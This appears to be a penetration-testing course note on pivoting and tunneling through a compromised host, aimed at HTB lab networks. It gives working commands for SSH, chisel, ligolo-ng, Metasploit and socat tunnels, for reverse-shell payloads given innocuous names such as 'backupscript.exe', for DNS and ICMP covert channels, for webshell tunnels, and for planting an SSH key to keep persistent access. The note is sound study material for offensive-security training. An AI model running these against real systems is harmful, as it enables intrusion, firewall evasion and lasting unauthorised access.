# Pivoting, Tunneling & Port Forwarding

#Pivoting #Tunnel #Tunneling #PortForwarding #SOCKS #Chisel #Ligolo #proxychains #sshuttle #dnscat2 #reGeorg #DNSTunneling #ICMPTunneling #LateralMovement #macOS

## What is this?

Use a compromised host (pivot/beachhead) to relay traffic into internal network segments not reachable from the attack machine. Covers dynamic SOCKS proxies, local/remote port forwarding, SSH tunneling, Ligolo-ng, Chisel, and proxychains. Essential for lateral movement after initial access. Pairs with [[Password Attacks]], [[Metasploit]], [[Exploit & File Transfers]].

---

## Tools

| Tool | Purpose |
|---|---|
| [[Tools/Remote Access/ligolo-ng\|Ligolo-ng]] | TUN agent tunnel — transparent routing, no proxychains needed (preferred) |
| [[Tools/Remote Access/Chisel\|Chisel]] | TCP/UDP tunnel over HTTP — SOCKS5 support |
| `ssh` | Native port forwarding (`-L`, `-R`, `-D`) + dynamic SOCKS proxy (standard binary) |
| [[Tools/Remote Access/Proxychains\|proxychains]] | Route any tool through a SOCKS/HTTP proxy |
| [[Tools/Payloads & Shells/metasploit\|Metasploit]] | `route`/autoroute, `socks_proxy`, `portfwd` modules |
| [[Tools/Remote Access/sshuttle\|sshuttle]] | VPN-over-SSH — routes entire subnet transparently |
| [[Tools/Remote Access/socat\|socat]] | Port relay and forwarding (incl. UDP) |
| [[Tools/Remote Access/dnscat2\|dnscat2]] | DNS-tunneled C2 + covert pivoting |
| [[Tools/Remote Access/reGeorg\|reGeorg]] | SOCKS proxy over HTTP via an uploaded webshell — when no direct egress |
| [[Tools/Network/netsh\|netsh]] | Windows built-in `portproxy` port forwarding |
| [rpivot](https://github.com/klsecservices/rpivot) | Reverse SOCKS proxy for restricted egress (legacy, Python 2) |
| [ptunnel-ng](https://github.com/utoni/ptunnel-ng) | TCP-over-ICMP tunnel — when only ping egress is allowed |

---

## Core Concepts

| Term | Meaning |
|------|---------|
| **Pivot Host** / Beachhead / Jump Host | Compromised host used to reach other network segments |
| **Pivoting** | Using a compromised host to move laterally into other networks |
| **Tunneling** | Encapsulating traffic inside another protocol to bypass firewalls |
| **Lateral Movement** | Expanding access to additional hosts, apps, and services within a segment |
| **Port Forwarding** | Redirecting traffic from one port/host to another |
| **SOCKS4** | TCP proxy — no auth, no UDP |
| **SOCKS5** | TCP proxy — supports auth and UDP |
| **Transparent Proxy** | Intercepts traffic from non-proxy-aware tools and routes it through a tunnel |

```mermaid
flowchart LR
    Atk["Attacker<br/>10.10.14.x"] -->|"initial access"| Pivot
    subgraph Pivot["Pivot / Beachhead — dual-homed"]
        direction TB
        Ext["ext NIC<br/>10.129.x.x"]
        Int["int NIC<br/>172.16.5.129"]
    end
    Pivot -->|"relays traffic"| Net
    subgraph Net["Internal subnet 172.16.5.0/24 — no direct route from attacker"]
        direction TB
        H1["172.16.5.19<br/>SMB / RDP"]
        H2["172.16.5.25"]
        DC["172.16.5.5<br/>Domain Controller"]
    end
```

---

## Network Enumeration (from pivot host)

```bash
# Linux
ip a                    # Interfaces and IPs
ip route                # Routing table — shows which subnets are reachable
cat /etc/hosts
arp -a                  # Adjacent hosts from ARP cache

# Windows
ipconfig /all
route print
arp -a
```

### Ping sweeps (discover hosts in internal subnet)

```bash
# Linux bash
for i in {1..254}; do (ping -c 1 172.16.5.$i | grep "bytes from" &); done

# Windows CMD
for /L %i in (1,1,254) do ping 172.16.5.%i -n 1 -w 100 | find "Reply"

# Windows PowerShell
1..254 | % {"172.16.5.$($_): $(Test-Connection -Count 1 -ComputerName 172.16.5.$($_) -Quiet)"}

# Metasploit
run post/multi/gather/ping_sweep RHOSTS=172.16.5.0/23
```

---

## SSH Port Forwarding

Which side hosts the listener is the whole game — `-L` and `-D` listen on the attacker, `-R` listens on the pivot:

```mermaid
flowchart LR
    subgraph L["-L  local forward"]
        direction LR
        La["Attacker<br/>listen :1234"] -->|"SSH"| Lp["Pivot"] -->|"connects"| Lt["Target :3306"]
    end
    subgraph R["-R  remote / reverse forward"]
        direction LR
        Rp["Pivot<br/>listen :9090"] -->|"SSH back"| Ra["Attacker"] -->|"connects"| Rs["Attacker svc :9050"]
    end
    subgraph D["-D  dynamic SOCKS"]
        direction LR
        Da["Attacker<br/>SOCKS :9050"] -->|"SSH"| Dp["Pivot"] -->|"any host : any port"| Dn["Internal network"]
    end
```

### Local port forwarding (-L)

Forward a port on your local machine through SSH to a service on the remote side.

```bash
# Forward localhost:1234 → target:3306 (MySQL)
ssh -L 1234:localhost:3306 user@10.129.202.64

# Multiple ports
ssh -L 1234:localhost:3306 -L 8080:localhost:80 user@10.129.202.64

# Verify
nmap -v -sV -p1234 localhost
netstat -antp | grep 1234
```

> [!warning] **Forwarding a loopback-only web UI? Firefox will bypass your proxy for `localhost`.** When you pull an internal service to `127.0.0.1:<port>` with `-L` and try to view it through Burp, Firefox sends localhost traffic **direct**, so Burp sees nothing and the requests never get logged/intercepted. Fix: `about:config` → set **`network.proxy.allow_hijacking_localhost = true`** (or forward to a `/etc/hosts` alias instead of `127.0.0.1`). Same trap bites any "proxy the tunneled loopback app" workflow.

### Dynamic port forwarding (-D) — SOCKS proxy

Creates a SOCKS proxy on your local machine — route all proxychains traffic through it. One listener reaches *any* host/port the pivot can reach, instead of one tunnel per service.

```bash
ssh -D 9050 user@10.129.202.64
```

Then configure proxychains and use normally:

```bash
proxychains nmap -sT -Pn -p22,80,443 172.16.5.19
proxychains xfreerdp /v:172.16.5.19 /u:victor /p:pass@123
```

### Remote / reverse port forwarding (-R)

Pivot host connects out to attacker and creates a reverse tunnel. Useful when you can't reach the pivot directly.

```bash
# Run on ATTACKER — tells pivot host to forward its port 9090 → attacker's port 9050
ssh -R <pivotIP>:9090:0.0.0.0:9050 ubuntu@<pivotIP> -vN

# Safe default — bind the pivot's LOOPBACK (always allowed), then use it from on-box
ssh -R 9090:0.0.0.0:9050 ubuntu@<pivotIP> -vN
```

> [!warning] **A bind address on `-R` is ignored unless the pivot's sshd allows it.** `man 5 sshd_config`: *"By default, sshd binds remote port forwardings to the loopback address"* and **`GatewayPorts` defaults to `no`**. So `-R <pivotIP>:9090:...` quietly gives you `127.0.0.1:9090` **on the pivot** — other internal hosts can't reach it, and you get no error. To expose it network-wide the pivot needs `GatewayPorts yes` (bind wildcard) or `clientspecified` (honour your address) in `/etc/ssh/sshd_config` + an sshd reload — a config change on a target, so prefer the loopback form, or relay it onward with socat/netsh instead.

### SSH ProxyJump (-J)

Chain SSH through one or more jump hosts without setting up a tunnel manually.

```bash
# SSH directly to internal host via pivot
ssh -J user@10.129.202.64 user@172.16.5.19

# Multiple hops
ssh -J user@pivot1,user@pivot2 user@internal-host

# Use with SCP through a jump host
scp -J user@pivot /tmp/file user@172.16.5.19:/tmp/file
```

### SSH ProxyCommand (older alternative to -J)

```bash
ssh -o ProxyCommand="ssh -W %h:%p user@pivot" user@172.16.5.19
```

---

## ProxyChains

Forces non-proxy-aware tools to route through a SOCKS proxy.

### Config

```bash
sudo nano /etc/proxychains.conf
# Or:
sudo nano /etc/proxychains4.conf
```

Key settings:

```bash
# At the bottom — set your proxy
socks4  127.0.0.1 9050    # for SSH -D or Metasploit socks4a
socks5  127.0.0.1 1080    # for ligolo-ng, chisel, SOCKS5 proxies

# Optional — disable DNS leak protection if causing issues
# proxy_dns
```

```bash
# Verify tunnel is working
curl --socks5 127.0.0.1:1080 http://172.16.5.19

# Then use normally
proxychains nmap -sT -Pn -p22,80,443,3389 172.16.5.19
proxychains crackmapexec smb 172.16.5.0/24
proxychains xfreerdp /v:172.16.5.19 /u:victor /p:pass@123
proxychains firefox-esr http://172.16.5.135:80
```

> ProxyChains can be slow. Use `-sT` (TCP connect) with nmap — SYN scan doesn't work through proxies.

---

## Chisel

Fast TCP/UDP tunneling over HTTP, encrypted with SSH. One binary, works on Linux and Windows.

### Get binary

```bash
# Release assets are VERSION-STAMPED (chisel_1.12.0_linux_amd64.gz), so a static
# /releases/latest/download/chisel_linux_amd64.gz URL 404s. Resolve it from the API:
curl -s https://api.github.com/repos/jpillora/chisel/releases/latest \
  | grep -o 'https://[^"]*linux_amd64\.gz' | head -1 | xargs -r curl -sLO
gunzip chisel_*_linux_amd64.gz && mv chisel_*_linux_amd64 chisel && chmod +x chisel

# Kali also packages it — check before downloading anything
which chisel || sudo apt install chisel

# Windows / macOS pivots: swap the grep for windows_amd64.gz or darwin_arm64.gz
# Transfer to pivot host
scp chisel user@10.129.202.64:~/
```

### Forward SOCKS (pivot hosts the server)

```bash
# Pivot host — run chisel server
./chisel server -v -p 1234 --socks5

# Attacker — connect and create SOCKS proxy on local port 1080
./chisel client -v 10.129.202.64:1234 socks
# Edit /etc/proxychains.conf: socks5 127.0.0.1 1080
```

### Reverse SOCKS (attacker hosts the server — preferred when pivot can't receive inbound)

```bash
# Attacker — run reverse server (--reverse is all R: remotes need)
sudo ./chisel server --reverse -v -p 1234

# Pivot host — connect back to attacker
./chisel client -v 10.10.14.17:1234 R:socks
# Proxy on attacker at 127.0.0.1:1080
```

> [!note] **`--socks5` is for *forward* SOCKS only** — it enables the *server's* own SOCKS endpoint, which a client reaches with a plain `socks` remote. For `R:socks` the exit node is the **client**, so `--reverse` alone is enough (tested both ways on chisel 1.12.1: identical result). Harmless to pass, but it misleads you about which side proxies.

### Port forwarding with chisel

```bash
# Forward attacker port 8080 → internal target 172.16.5.19:80
./chisel client 10.129.202.64:1234 8080:172.16.5.19:80

# Reverse forward — internal target port accessible on attacker
./chisel client 10.10.14.17:1234 R:8080:172.16.5.19:80

# Expose the PIVOT'S OWN loopback service (remote-host defaults to the
# server's 127.0.0.1) — the stable-SSH trick below in one remote
./chisel client 10.10.14.17:1234 R:2222:127.0.0.1:22
```

### Chisel carries UDP too

The remote spec takes a trailing `/<protocol>` (defaults to `tcp`), so chisel tunnels UDP without a separate socat relay — useful for internal DNS, SNMP, and Kerberos/NTP:

```bash
# Attacker's 15353/udp → internal DNS server 172.16.5.10:53
./chisel client 10.129.202.64:1234 15353:172.16.5.10:53/udp
dig -p 15353 @127.0.0.1 inlanefreight.local

# Reverse direction works the same
./chisel client 10.10.14.17:1234 R:1161:172.16.5.20:161/udp
```

> [!warning] **UDP *through SOCKS* is a different feature and isn't in the shipped build.** Upstream master added `udpsocks` / `R:udpsocks` (SOCKS5 UDP ASSOCIATE), but Kali's **1.12.1** help lists only the `/udp` remote form above — so proxychains still can't carry UDP here. Check your build with `chisel client --help` before planning around it; otherwise relay UDP with [[#UDP Pivoting via Socat|socat]].

---

## Scenario — Turn a foothold into a stable SSH shell (localhost-bound sshd)

The single most common privesc-stabilization chain: you have a shell, the box runs SSH, but your external `nmap` says **port 22 is closed/filtered**. It usually isn't off — `sshd` is **bound to `127.0.0.1`** (or firewalled from the VPN), so it's invisible from outside but fully reachable *from the box itself*. Drop a key, tunnel the loopback port back to yourself, and SSH in for a fully-interactive, persistent session — no more fragile reverse shell. This is the shape of HTB **Era** (worked example below).

```mermaid
flowchart TD
    A["Foothold shell<br/>(reverse shell / webshell, low-priv user A)"] --> B{"Target account?<br/>need one with a real shell<br/>+ the loot"}
    B -->|already user B| D
    B -->|creds reused| C["su user B<br/>(e.g. su eric, password from cracked DB)"]
    C --> D["Drop YOUR public key<br/>into ~userB/.ssh/authorized_keys"]
    D --> E{"Is sshd actually listening?<br/>ss -tlnp | grep ':22'"}
    E -->|"127.0.0.1:22 only"| F["Reverse-tunnel the loopback port<br/>chisel R: / ssh -R / ligolo 240.0.0.1"]
    E -->|"0.0.0.0:22, just VPN-filtered"| F
    F --> G["ssh -i yourkey through the tunnel<br/>= stable interactive shell as user B"]
```

**The chain, step by step (reusable):**

1. **Confirm SSH is really there, just internal.** A closed port on your scan proves nothing — check on-box:
   ```bash
   ss -tlnp | grep ':22'          # LISTEN 127.0.0.1:22  → bound to loopback, external scan can't see it
   ps aux | grep '[s]shd'         # daemon is running
   ```
2. **Land on the right account.** You want the user who owns the flag / has a real login shell. If that's not the user you landed as but you have their password (classic: reused from a cracked app DB), `su` to them first:
   ```bash
   su eric        # password 'america' reused from the web-app DB
   ```
3. **Drop your key** into that user's `authorized_keys` — see [[Class notes/HTB Academy/CPTS v2 (claude)/Linux Priv Esc#Stabilize First — Drop an SSH Key (no password needed)|Linux Priv Esc → Drop an SSH Key]] for perms/pitfalls (`~/.ssh` 700, `authorized_keys` 600, or sshd silently refuses):
   ```bash
   # attacker:  ssh-keygen -t ed25519 -f eric_key -N ''   → copy eric_key.pub
   mkdir -p ~/.ssh && chmod 700 ~/.ssh
   echo 'ssh-ed25519 AAAA... attacker' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
   ```
4. **Bring loopback:22 back to your box.** Any reverse tunnel works; pick by what the pivot can reach. Reverse-port-forward is cleanest for one service:
   ```bash
   # Attacker — chisel reverse server (reverse-proxy port convention: 9001+)
   sudo ./chisel server --reverse -v -p 9001

   # Pivot (target) — expose ITS 127.0.0.1:22 on the attacker's 127.0.0.1:2222
   ./chisel client 10.10.14.x:9001 R:2222:127.0.0.1:22
   ```
   Or reverse **SOCKS** + proxychains, if you'd rather one proxy for everything (`127.0.0.1` then means the *pivot's* loopback):
   ```bash
   sudo ./chisel server --reverse -v -p 9001 --socks5      # attacker
   ./chisel client 10.10.14.x:9001 R:socks                  # pivot
   # /etc/proxychains.conf: socks5 127.0.0.1 1080
   ```
   Alternatives: `ssh -R 2222:127.0.0.1:22 attacker@10.10.14.x` from the pivot, or ligolo's [[#Reach the pivot's OWN localhost services (240.0.0.1)|240.0.0.1 loopback mapping]].
5. **SSH in over the tunnel** with your key — a real TTY, survives dropped connections, `sudo`/`su`/`vi` all work, and it doubles as persistence:
   ```bash
   ssh -i eric_key -p 2222 eric@127.0.0.1          # port-forward form
   proxychains ssh -i eric_key eric@127.0.0.1      # reverse-SOCKS form
   ```

> [!tip] **Why not just `ssh -R` from the pivot and skip chisel?** You can — if the pivot has an `ssh` client and can reach your listener. chisel wins when the pivot's outbound is HTTP-only, when there's no `ssh` binary, or when you want the tunnel to survive independently of a shell. All three routes deliver the same thing: the target's `127.0.0.1:22` on your loopback.

> [!warning] **Key works, session dies instantly?** That's not an auth failure — auth already succeeded (you'd see `Last login:` first). A broken login script (`/etc/profile`, `~/.profile`) under `set -e` is killing the shell. Force a non-login shell: `ssh -i eric_key -p 2222 eric@127.0.0.1 -t 'bash --noprofile --norc'`. Full detail in [[Class notes/HTB Academy/CPTS v2 (claude)/Linux Priv Esc|Linux Priv Esc]].

---

## ligolo-ng

Modern reverse tunneling tool. Creates a TUN interface on the attacker — routed traffic goes directly through the tunnel without proxychains (it builds a userland network stack with gVisor). Much faster than chisel + proxychains for scanning.

Two binaries: `proxy` (runs on attacker) and `agent` (runs on pivot).

> [!important] **v0.6+ does everything from the console — no manual `ip` commands.** Older guides (and the manual method below) use `ip tuntap`/`ip route`. On ligolo-ng ≥ v0.6 create the interface and routes *inside the proxy console* instead — cleaner, no root `ip` juggling, and routes persist to the config file:
> ```text
> ligolo-ng » interface_create --name ligolo
> ligolo-ng » interface_add_route --name ligolo --route 172.16.5.0/24
> ligolo-ng » session                         # select the agent's session
> [Agent : ...] » tunnel_start --tun ligolo    # traffic now flows
> ```
> Then scan directly: `nmap -sV 172.16.5.19` (no proxychains). The manual `ip` method below still works and is fine to know for older builds.

### Setup — one time on attacker (Kali), *manual method / older builds*

```bash
# Create TUN interface (skip this if you used interface_create in the console)
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
```

### Get binaries

```bash
# Assets are version-stamped (ligolo-ng_agent_0.9.2_linux_amd64.tar.gz), so the old
# /releases/latest/download/agent_linux_amd64.tar.gz URL 404s. Resolve from the API:
API=https://api.github.com/repos/nicocha30/ligolo-ng/releases/latest
curl -s $API | grep -o 'https://[^"]*proxy_[0-9.]*_linux_amd64\.tar\.gz' | head -1 | xargs -r curl -sLO
curl -s $API | grep -o 'https://[^"]*agent_[0-9.]*_linux_amd64\.tar\.gz' | head -1 | xargs -r curl -sLO
tar -xzf ligolo-ng_proxy_*_linux_amd64.tar.gz
tar -xzf ligolo-ng_agent_*_linux_amd64.tar.gz

# Other pivot OSes — swap the pattern (agent builds: windows, darwin, freebsd, openbsd;
# each amd64/arm64, so an Apple-Silicon or ARM pivot is covered too)
curl -s $API | grep -o 'https://[^"]*agent_[0-9.]*_windows_amd64\.zip' | head -1 | xargs -r curl -sLO
```

### Start proxy on attacker

```bash
sudo ./proxy -selfcert -laddr 0.0.0.0:11601
```

### Run agent on pivot host

```bash
# Linux pivot
./agent -connect 10.10.14.x:11601 -ignore-cert

# Windows pivot
.\agent.exe -connect 10.10.14.x:11601 -ignore-cert
```

### In the proxy console (after agent connects)

```bash
ligolo-ng » session                     # list sessions
ligolo-ng » session                     # select session (enter number)
[Agent] » start                         # start the tunnel (alias of tunnel_start)
```

> [!tip] **`autoroute` does interface + routes + tunnel in one step.** After selecting the session, `autoroute` reads the agent's own interface list, prompts you to multi-select which of its subnets to route, then creates the interface, adds those routes, and starts the tunnel — the fastest path when you just want "route whatever this pivot can see." The step-by-step commands below are the manual equivalent when you want control over naming/subnets.

### Add route to internal subnet (attacker)

```bash
# Route traffic for internal subnet through the ligolo TUN interface
sudo ip route add 172.16.5.0/24 dev ligolo

# Verify
ip route show
ping 172.16.5.19       # direct ping — no proxychains needed
nmap -sV 172.16.5.19   # direct scan
```

### Reach the pivot's OWN localhost services (240.0.0.1)

A service bound to `127.0.0.1` on the pivot (a DB, an admin panel, a second C2) isn't reachable through a normal subnet route — from the attacker, `127.0.0.1` means *your* machine. ligolo maps the agent's loopback to the reserved address **`240.0.0.1`**. Route it, then hit `240.0.0.1`:

```text
ligolo-ng » interface_add_route --name ligolo --route 240.0.0.1/32
# manual method: sudo ip route add 240.0.0.1/32 dev ligolo
```

```bash
# Now the pivot's own 127.0.0.1:3306 is reachable at 240.0.0.1:3306
mysql -h 240.0.0.1 -u root -p
curl http://240.0.0.1:8080/
```

### Agent bind mode (agent listens instead of connecting back)

When the pivot can't dial out to you (strict egress) but you *can* reach the pivot, flip the direction — the agent listens and the proxy connects to it:

```bash
# On the pivot — agent binds and waits.  -bind TAKES THE ADDRESS itself:
./agent -bind 0.0.0.0:11601

# In the proxy console — connect out to the agent
ligolo-ng » connect_agent --ip <pivot_ip>:11601 --ignore-cert
```

> [!warning] **`-laddr` and `-selfcert` are *proxy* flags, not agent flags.** The agent's bind option is a single string flag — `-bind ip:port` — so `-bind -laddr …` makes Go read `-laddr` as `-bind`'s value and the listener never comes up right. Verified against `cmd/agent/main.go`: the agent's flags are `-connect`, `-bind`, `-ignore-cert`, `-accept-fingerprint`, `-proxy` (route the connect-back through an HTTP/SOCKS proxy the pivot already has), `-ua`, `-retry`/`-retry-delay`, `-reconnect`/`-reconnect-delay`/`-reconnect-timeout`, `-v`, `-version`. The TLS/cert and `-laddr` listen-address flags live on the *proxy* side.

### Double pivot with ligolo-ng (pivot → internal host → deeper subnet)

Add a listener on the pivot host that forwards to a third host:

```text
[Agent] » listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601
```

Run a second agent on the internal host, connecting to the pivot's listener:

```bash
./agent -connect 172.16.5.19:11601 -ignore-cert
```

Back in the proxy console — a new session appears. Select it, start it, add the new subnet route:

```bash
sudo ip route add 172.16.6.0/24 dev ligolo
```

---

## Metasploit Pivoting

### SOCKS proxy via Metasploit

```bash
use auxiliary/server/socks_proxy
set SRVPORT 9050
set SRVHOST 0.0.0.0
set version 4a
run -j

# Edit /etc/proxychains.conf: socks4 127.0.0.1 9050
```

### Autoroute (tell Metasploit to route subnet through a session)

```bash
use post/multi/manage/autoroute
set SESSION 1
set SUBNET 172.16.5.0
run

# Or from meterpreter session directly
run autoroute -s 172.16.5.0/23
run autoroute -p            # list active routes
```

### Port forwarding from meterpreter

```bash
# Forward: local 3300 → internal 172.16.5.19:3389
portfwd add -l 3300 -p 3389 -r 172.16.5.19

# Reverse forward: internal host port 1234 → attacker 8081
portfwd add -R -l 8081 -p 1234 -L 10.10.14.18
```

> [!note] **The flags change meaning when `-R` is set** (from meterpreter's `portfwd` source). Easy to reverse by accident:
>
> | Flag | Forward (default) | Reverse (`-R`) |
> |---|---|---|
> | `-l` | local port to **listen** on (your box) | local port to **connect** to |
> | `-p` | remote port to **connect** to | remote port to **listen** on |
> | `-r` | remote host to connect to | — |
> | `-L` | local host to listen on (optional) | local host to connect to |

### Multi/handler for reverse shell through pivot

```bash
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LPORT 8081
set LHOST 0.0.0.0
run
```

### Msfvenom — staged payloads for pivoting

```bash
# Windows reverse — connects back through pivot
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=172.16.5.129 LPORT=1234 -f exe -o backupscript.exe

# Linux reverse
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.10.14.18 LPORT=8080 -f elf -o backupjob

# Bind shell on victim (attacker connects to victim)
msfvenom -p windows/x64/meterpreter/bind_tcp LPORT=8443 -f exe -o backupscript.exe
```

---

## Socat (port relay)

Useful on a pivot host to forward traffic without SSH.

```bash
# Pivot listens on 8080, forwards to attacker:80
socat TCP4-LISTEN:8080,fork TCP4:10.10.14.18:80

# Pivot listens on 8080, forwards to internal:8443
socat TCP4-LISTEN:8080,fork TCP4:172.16.5.19:8443
```

### UDP Pivoting via Socat

For services that use UDP (DNS, SNMP, NTP) — TCP tunnels won't carry them; relay with socat on the pivot host.

```bash
# Forward UDP port 53 from pivot → internal DNS server
# Run on pivot host:
socat UDP4-LISTEN:53,fork UDP4:172.16.5.10:53

# Forward UDP 161 (SNMP) → internal host
socat UDP4-LISTEN:161,fork UDP4:172.16.5.20:161

# Then query against pivot's IP from attacker:
snmpwalk -v2c -c public 10.129.202.64 1.3.6.1.2.1.1
dig @10.129.202.64 inlanefreight.local
```

---

## sshuttle

Python transparent proxy — creates iptables rules on attacker to route a subnet through SSH. No proxychains needed.

```bash
sudo apt-get install sshuttle

# Route 172.16.5.0/23 through SSH to pivot
sudo sshuttle -r ubuntu@10.129.202.64 172.16.5.0/23 -v

# Multiple subnets
sudo sshuttle -r ubuntu@10.129.202.64 172.16.5.0/23 10.10.10.0/24 -v

# Let sshuttle discover the pivot's own subnets, and forward DNS through the tunnel
sudo sshuttle -r ubuntu@10.129.202.64 -N --dns -v
```

| Flag | Use |
|---|---|
| `-N` / `--auto-nets` | ask the pivot for its routes instead of naming subnets by hand |
| `--dns` | capture local DNS and resolve it on the pivot — needed to reach AD hosts by name |
| `-H` / `--auto-hosts` | scan for internal hostnames and add them to your `/etc/hosts` |
| `-x <subnet>` | exclude a subnet (e.g. keep your SSH route out of the tunnel) |
| `--python <path>` | point at the pivot's python if the default isn't found |

> Direct scans work without proxychains — sshuttle handles routing transparently. It needs **root on the attacker** (it installs firewall rules) and **python on the pivot**; it does **not** carry inbound/bind connections or non-IP protocols.

---

## rpivot

Python SOCKS4 proxy — useful when other tools aren't available.

```bash
git clone https://github.com/klsecservices/rpivot.git

# Attacker — start server (proxy on 9050, pivot connects on 9999)
python2.7 server.py --proxy-port 9050 --server-port 9999 --server-ip 0.0.0.0

# Transfer client to pivot host, then run:
python2.7 client.py --server-ip 10.10.14.18 --server-port 9999

# Use via proxychains
proxychains firefox-esr 172.16.5.135:80
```

---

## Windows Pivoting Tools

### Netsh portproxy (built-in)

```cmd
# Pivot listens on 8080, forwards to internal host:3389
netsh.exe interface portproxy add v4tov4 listenport=8080 listenaddress=10.129.15.150 connectport=3389 connectaddress=172.16.5.25

# Verify
netsh.exe interface portproxy show v4tov4

# Connect from attacker via RDP through pivot
xfreerdp /v:10.129.15.150:8080 /u:victor /p:pass@123

# Cleanup
netsh.exe interface portproxy delete v4tov4 listenport=8080 listenaddress=10.129.15.150
```

### Plink (Windows SSH client — PuTTY CLI)

```cmd
plink -ssh -D 9050 ubuntu@10.129.15.50
```

> [!tip] **Modern Windows has OpenSSH built in** (Windows 10 1809+ / Server 2019+) — `C:\Windows\System32\OpenSSH\ssh.exe`. So `ssh -D 9050`, `ssh -L`, and `ssh -R` often work on a Windows pivot with **no Plink needed**. Check with `where ssh` / `ssh -V`.

### SocksOverRDP (pivot through RDP sessions)

Uses RDP Dynamic Virtual Channels to tunnel SOCKS through an existing RDP session.

```bash
1. RDP into pivot host:
   xfreerdp /v:172.16.5.19 /u:victor /p:pass@123

2. On pivot host — register plugin:
   regsvr32.exe SocksOverRDP-Plugin.dll

3. From pivot host — RDP into internal host (plugin activates automatically)

4. On internal host — run server as admin:
   SocksOverRDP-Server.exe

5. Verify SOCKS listening on pivot (static port 1080):
   netstat -antb | findstr 1080

6. Configure Proxifier on pivot host → 127.0.0.1:1080
```

---

## macOS Pivoting Tools

A compromised Mac is a Unix pivot — most of this note works unchanged, with a few swaps:

| Need | macOS answer |
|---|---|
| SSH `-L`/`-R`/`-D`, ProxyJump | **native** — macOS ships OpenSSH; identical syntax to Linux |
| ligolo-ng agent | `darwin_amd64` **and** `darwin_arm64` (Apple Silicon) builds in releases — same console workflow |
| chisel | `darwin_amd64` / `darwin_arm64` builds; or `brew install chisel` |
| sshuttle (transparent) | works, but auto-selects the **`pf`** method (BSD packet filter), not Linux `nat`/iptables — needs root for `pfctl` |
| Windows `netsh portproxy` | no equivalent; use `pf` rdr rules or just socat |

```bash
# socat is the most portable relay on a Mac (brew install socat, or often already present)
socat TCP4-LISTEN:8080,fork TCP4:172.16.5.19:8443
```

> [!note] Internal routing from the Mac itself (`route add -net ...`) uses BSD `route` syntax, not iproute2 `ip route`. For scanning *through* the Mac, ligolo-ng's TUN interface runs on **your** attack box regardless of the pivot's OS — so the pivot being macOS changes only which `agent` binary you drop.

---

## DNS Tunneling (dnscat2)

Covert C2 channel over DNS. Bypasses firewalls that only allow DNS traffic.

```bash
# Attacker — start server
git clone https://github.com/iagox86/dnscat2.git
sudo ruby dnscat2.rb --dns host=10.10.14.18,port=53,domain=inlanefreight.local --no-cache

# Windows pivot — PowerShell client
git clone https://github.com/lukebaggett/dnscat2-powershell.git
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.14.18 -Domain inlanefreight.local -PreSharedSecret <key> -Exec cmd

# In dnscat2 server — drop to CMD shell
window -i 1
```

---

## ICMP Tunneling (ptunnel-ng)

Encapsulates TCP inside ICMP echo packets. Bypasses firewalls that block all TCP/UDP but allow ping.

```bash
# Transfer to pivot host
scp -r ptunnel-ng ubuntu@10.129.202.64:~/

# Pivot host — start server
sudo ./ptunnel-ng -r10.129.202.64 -R22

# Attacker — connect through ICMP tunnel
sudo ./ptunnel-ng -p10.129.202.64 -l2222 -r10.129.202.64 -R22

# Now SSH through the ICMP tunnel → creates SOCKS proxy
ssh -D 9050 -p2222 -l ubuntu 127.0.0.1

# Use via proxychains
proxychains nmap -sV -sT 172.16.5.19 -p3389
```

---

## Double Pivot — Scenario Overview

Goal: Attacker → Pivot1 → Pivot2 → Internal target (three hops)

```mermaid
flowchart LR
    Atk["Attacker"] --> P1
    subgraph P1["Pivot1 — dual-homed"]
        direction TB
        P1e["10.129.x.x"]
        P1i["172.16.5.129"]
    end
    P1 -->|"route 172.16.5.0/24"| P2
    subgraph P2["Pivot2 — dual-homed"]
        direction TB
        P2e["172.16.5.19"]
        P2i["172.16.6.x"]
    end
    P2 -->|"route 172.16.6.0/24"| T["Target<br/>172.16.6.10"]
```

### With ligolo-ng (recommended)

```bash
# 1. Attacker — start proxy, then create the interface + route Pivot1's subnet (console, v0.6+)
sudo ./proxy -selfcert -laddr 0.0.0.0:11601
#   ligolo-ng » interface_create --name ligolo
#   ligolo-ng » interface_add_route --name ligolo --route 172.16.5.0/24

# 2. Pivot1 — run agent back to attacker
./agent -connect 10.10.14.x:11601 -ignore-cert

# 3. Attacker console — select Pivot1's session and start its tunnel
#   ligolo-ng » session          (pick Pivot1)
#   [Agent1] » tunnel_start --tun ligolo

# 4. Pivot1 console — add a listener so Pivot2 can connect back THROUGH Pivot1
#   [Agent1] » listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601

# 5. Transfer agent to Pivot2 (reachable via 172.16.5.x now); Pivot2 connects to Pivot1's listener
./agent -connect 172.16.5.19:11601 -ignore-cert

# 6. Attacker console — new session (Pivot2) appears; make a 2nd interface + route the deeper subnet
#   ligolo-ng » interface_create --name ligolo2
#   ligolo-ng » interface_add_route --name ligolo2 --route 172.16.6.0/24
#   ligolo-ng » session          (pick Pivot2)
#   [Agent2] » tunnel_start --tun ligolo2
```

### With SSH -J (simpler for SSH-only chains)

```bash
ssh -J user@pivot1,user@pivot2 user@172.16.6.10
```

### With nested SSH tunnels (manual)

```bash
# On attacker — forward local 8022 → pivot1:22
ssh -L 8022:pivot2:22 user@pivot1 -N

# Then in another terminal — SSH to pivot2 via the forwarded port
ssh -p 8022 user@localhost -D 9050 -N

# Now proxychains routes through pivot1 → pivot2
```

---

## reGeorg (HTTP Tunnel via Webshell)

When no direct TCP egress is available from the pivot but the web server accepts uploads — drop a tunnel webshell and SOCKS proxy through HTTP requests.

```bash
# Clone
git clone https://github.com/sensepost/reGeorg.git

# Upload the appropriate webshell to the target's web root
# PHP:  tunnel.php
# ASPX: tunnel.aspx
# JSP:  tunnel.jsp
# Tomcat: tunnel.war → extract tunnel.jsp into webroot

# Start the SOCKS proxy — points at the uploaded shell
# (original sensepost/reGeorg is Python2; use the py3 fork or `python2 reGeorgSocksProxy.py`)
python2 reGeorgSocksProxy.py -p 1080 -u http://target.com/tunnel.php

# Use via proxychains
# /etc/proxychains.conf: socks5 127.0.0.1 1080
proxychains nmap -sT -Pn -p22,445,3389 172.16.5.19
```

